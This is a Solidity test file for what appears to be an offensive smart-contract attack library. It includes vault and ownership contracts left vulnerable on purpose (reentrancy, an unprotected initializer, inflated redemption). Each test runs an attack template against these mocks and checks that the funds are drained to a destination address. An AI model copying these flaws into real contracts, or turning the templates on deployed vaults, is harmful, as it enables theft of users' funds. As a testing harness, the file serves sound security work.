// SPDX-License-Identifier: MIT
pragma solidity >=0.8.19;

import {TestBase} from "./TestBase.sol";
import {AttackBase} from "../src/AttackBase.sol";
import {ReentrancyAttack} from "../src/templates/ReentrancyAttack.sol";
import {AccessControlAttack} from "../src/templates/AccessControlAttack.sol";
import {AccountingAttack} from "../src/templates/AccountingAttack.sol";
import {PricingAttack} from "../src/templates/PricingAttack.sol";
import {LiquidityAttack} from "../src/templates/LiquidityAttack.sol";
import {AttackFactory} from "../src/AttackFactory.sol";

/// @notice Vulnerable vault: sends ETH before zeroing the caller's balance.
/// @dev Solidity 0.8-safe reentrancy variant (assignment-to-zero is idempotent
/// across nested frames; decrement would underflow and revert).
contract VulnerableVault {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "insufficient");
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}

contract MockToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice ERC4626-style vault whose share price is inflated (simulates a
/// rounding/donation accounting bug that pays 2x on redeem).
contract MockVault {
    MockToken public asset;
    mapping(address => uint256) public shares;

    constructor(MockToken asset_) {
        asset = asset_;
    }

    function transferShares(address to, uint256 amount) external {
        shares[msg.sender] -= amount;
        shares[to] += amount;
    }

    function balanceOf(address who) external view returns (uint256) {
        return shares[who];
    }

    function deposit(uint256 amount, address to) external returns (uint256) {
        asset.transferFrom(msg.sender, address(this), amount);
        shares[to] += amount;
        return amount;
    }

    function redeem(uint256 amount, address to, address owner_) external returns (uint256) {
        require(shares[owner_] >= amount, "shares");
        shares[owner_] -= amount;
        asset.transfer(to, amount * 2);
        return amount * 2;
    }
}

/// @notice Unprotected-owner contract for the access-control template test.
contract OpenOwnable {
    address public owner;
    function initialize(address newOwner) external {
        owner = newOwner;
        payable(msg.sender).transfer(address(this).balance);
    }
    receive() external payable {}
}

contract AttackLibraryTest is TestBase {
    address payable internal constant OWNER = payable(address(0xBEEF));
    address payable internal constant DEST = payable(address(0xCAFE));

    function test_reentrancy_template_drains_vault() public {
        VulnerableVault vault = new VulnerableVault();
        address alice = address(0xA11CE);
        vm.deal(alice, 10 ether);
        vm.prank(alice);
        vault.deposit{value: 5 ether}();

        ReentrancyAttack attack = new ReentrancyAttack(OWNER, DEST);
        vm.deal(OWNER, 1 ether);
        bytes memory params = abi.encode(
            address(vault),
            abi.encodeWithSelector(VulnerableVault.deposit.selector),
            abi.encodeWithSelector(VulnerableVault.withdraw.selector, uint256(1 ether)),
            uint256(1 ether)
        );
        vm.prank(OWNER);
        attack.run{value: 1 ether}(params);
        assertGe(DEST.balance, 4 ether);
    }

    function test_access_template_sweeps_unprotected_balance() public {
        OpenOwnable target = new OpenOwnable();
        vm.deal(address(target), 2 ether);
        AccessControlAttack attack = new AccessControlAttack(OWNER, DEST);
        bytes memory params = abi.encode(
            address(target),
            abi.encodeWithSelector(OpenOwnable.initialize.selector, address(attack)),
            address(0),
            uint256(1 ether)
        );
        vm.prank(OWNER);
        attack.run(params);
        assertGe(DEST.balance, 2 ether);
        assertEq(target.owner(), address(attack));
    }

    function test_accounting_template_redeems_inflated_shares() public {
        MockToken token = new MockToken();
        MockVault vault = new MockVault(token);
        token.mint(address(vault), 100 ether);       // vault has the payout liquidity
        token.mint(address(this), 10 ether);
        token.approve(address(vault), 10 ether);
        vault.deposit(10 ether, address(this));       // this owns 10 shares
        vault.transferShares(address(0xAD), 0);       // keep signature warm (no-op)
        AccountingAttack attack = new AccountingAttack(OWNER, DEST);
        vault.transferShares(address(attack), 10 ether);  // attack owns 10 shares
        bytes memory params = abi.encode(address(vault), address(token), uint256(0), uint256(0));
        vm.prank(OWNER);
        attack.run(params);
        assertEq(token.balanceOf(DEST), 20 ether);
    }

    function test_pricing_template_sweeps_token() public {
        MockToken token = new MockToken();
        PricingAttack attack = new PricingAttack(OWNER, DEST);
        token.mint(address(attack), 7 ether);
        bytes memory params = abi.encode(address(0x1234), hex"", address(token), uint256(0));
        vm.prank(OWNER);
        attack.run(params);
        assertEq(token.balanceOf(DEST), 7 ether);
    }

    function test_liquidity_template_sweeps_token() public {
        MockToken token = new MockToken();
        LiquidityAttack attack = new LiquidityAttack(OWNER, DEST);
        token.mint(address(attack), 9 ether);
        address[] memory targets = new address[](0);
        bytes[] memory calls = new bytes[](0);
        bytes memory params = abi.encode(address(0), address(0), uint256(0), targets, calls, address(token), uint256(0));
        vm.prank(OWNER);
        attack.run(params);
        assertEq(token.balanceOf(DEST), 9 ether);
    }

    function test_factory_create2_compute_matches_deploy() public {
        AttackFactory factory = new AttackFactory();
        bytes memory creation = type(MockToken).creationCode;
        bytes32 salt = keccak256("ultron-test-salt");
        address predicted = factory.computeAddress(salt, keccak256(creation));
        assertTrue(predicted != address(0));
        address deployed = factory.deploy(salt, creation);
        assertEq(deployed, predicted);
        assertTrue(deployed.code.length > 0);
    }
}
